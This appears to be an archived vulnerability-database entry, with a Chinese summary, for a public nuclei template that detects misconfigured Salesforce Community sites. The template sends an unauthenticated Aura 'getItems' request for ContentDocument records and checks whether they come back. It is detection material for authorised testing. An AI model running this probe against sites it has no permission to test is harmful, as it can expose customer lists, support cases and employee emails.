---
title: 'salesforce-community-misconfig: Salesforce Community Misconfiguration'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Salesforce Community Misconfiguration
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/salesforce-community-misconfig.yaml
biupoc_url: https://poc.biu.life/ti/zjKIa0dLkyw-vD59dF60qZLJST3moBg_23ZZ4qre1g-MiHys7O-rsu5ZeMQjmRlLSPOD_sroa0vh-QgrK3eJCw-h3KybQlBl8g
references:
- https://pentest-tools.com/vulnerabilities-exploits/salesforce-community-misconfiguration_26595
- https://www.varonis.com/blog/misconfigured-salesforce-experiences
- https://www.salesforce.com/blog/misconfiguration-mistakes/
- https://www.obsidiansecurity.com/blog/salesforce-misconfiguration-continues-to-expose-links-to-the-public
- https://www.salesforce.com/blog/protecting-your-data-essential-actions-to-secure-experience-cloud-guest-user-access/
- https://www.autorabit.com/blog/misconfigured-settings-lead-to-data-leaks-in-salesforce-community-websites/
- https://www.enumerated.ie/index/salesforce
- https://doug-merrett.medium.com/salesforce-communities-security-issue-abe2b1c09973
- https://checkred.com/resources/case-study/data-exposure-in-salesforce-community-websites/
- https://www.linkedin.com/posts/mitiga-io_salesforce-misconfigurations-are-being-actively-activity-7437619409625677824-EZbf
---

# salesforce-community-misconfig: Salesforce Community Misconfiguration

> 数据来源：[BiuPoC](https://poc.biu.life/ti/zjKIa0dLkyw-vD59dF60qZLJST3moBg_23ZZ4qre1g-MiHys7O-rsu5ZeMQjmRlLSPOD_sroa0vh-QgrK3eJCw-h3KybQlBl8g) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Salesforce Community Misconfiguration
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

A misconfigured Salesforce Community may lead to sensitive Salesforce data being exposed to anyone on the internet. Anonymous users can query objects that contain sensitive information such as customer lists, support cases, and employee email addresses.

## PoC

```yaml
id: salesforce-community-misconfig

info:
  name: Salesforce Community Misconfiguration
  author: domwhewell-sage
  severity: medium
  description: |
    A misconfigured Salesforce Community may lead to sensitive Salesforce data being exposed to anyone on the internet. Anonymous users can query objects that contain sensitive information such as customer lists, support cases, and employee email addresses.
  reference:
    - https://www.varonis.com/blog/abusing-salesforce-communities
    - https://www.enumerated.ie/index/salesforce
  metadata:
    verified: true
    publicwww-query: sfsites
  tags: aura,unauth,salesforce,exposure,misconfig,vuln

variables:
  actions: '{"actions":[{"id":"{{randstr}}","descriptor":"serviceComponent://ui.force.components.controllers.lists.selectableListDataProvider.SelectableListDataProviderController/ACTION$getItems","callingDescriptor":"UNKNOWN","params":{"entityNameOrId":"ContentDocument","layoutType":"FULL","pageSize":20,"currentPage":0,"useTimeout":false,"getCount":true,"enableRowActions":false}}]}'

http:
  - method: GET
    path:
      - "{{RootURL}}/s/"
    redirects: true
    max-redirects: 1

    matchers:
      - type: status
        status:
          - 200
        internal: true

    extractors:
      - type: regex
        name: aura_context
        part: body
        group: 1
        regex:
          - '\/s\/sfsites\/l\/([a-zA-Z0-9\-_~.%]+)\/[^\/]+\.js'
        internal: true

  - method: POST
    path:
      - "{{RootURL}}/s/sfsites/aura"
    headers:
      Content-Type: application/x-www-form-urlencoded
    body: |
      message={{url_encode(actions)}}&aura.context={{aura_context}}&aura.token=null

    matchers:
      - type: word
        part: body
        words:
          - "recordTypeInfo"
# digest: 4a0a00473045022100a572fe733c24f31b3bdd8cc8591f29a111ac6239d3b8cca5119f8859f3390f80022002cd90211a9a2fac66be5e4c8272a4e966e37de1ceadff0d56b6d0ae9d7e124c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_salesforce-community-misconfig-salesforce-community-misconfiguration.yaml`](../../pocs/2025/2025_salesforce-community-misconfig-salesforce-community-misconfiguration.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/salesforce-community-misconfig.yaml
- https://pentest-tools.com/vulnerabilities-exploits/salesforce-community-misconfiguration_26595
- https://www.varonis.com/blog/misconfigured-salesforce-experiences
- https://www.salesforce.com/blog/misconfiguration-mistakes/
- https://www.obsidiansecurity.com/blog/salesforce-misconfiguration-continues-to-expose-links-to-the-public
- https://www.salesforce.com/blog/protecting-your-data-essential-actions-to-secure-experience-cloud-guest-user-access/
- https://www.autorabit.com/blog/misconfigured-settings-lead-to-data-leaks-in-salesforce-community-websites/
- https://www.enumerated.ie/index/salesforce
- https://doug-merrett.medium.com/salesforce-communities-security-issue-abe2b1c09973
- https://checkred.com/resources/case-study/data-exposure-in-salesforce-community-websites/
- https://www.linkedin.com/posts/mitiga-io_salesforce-misconfigurations-are-being-actively-activity-7437619409625677824-EZbf
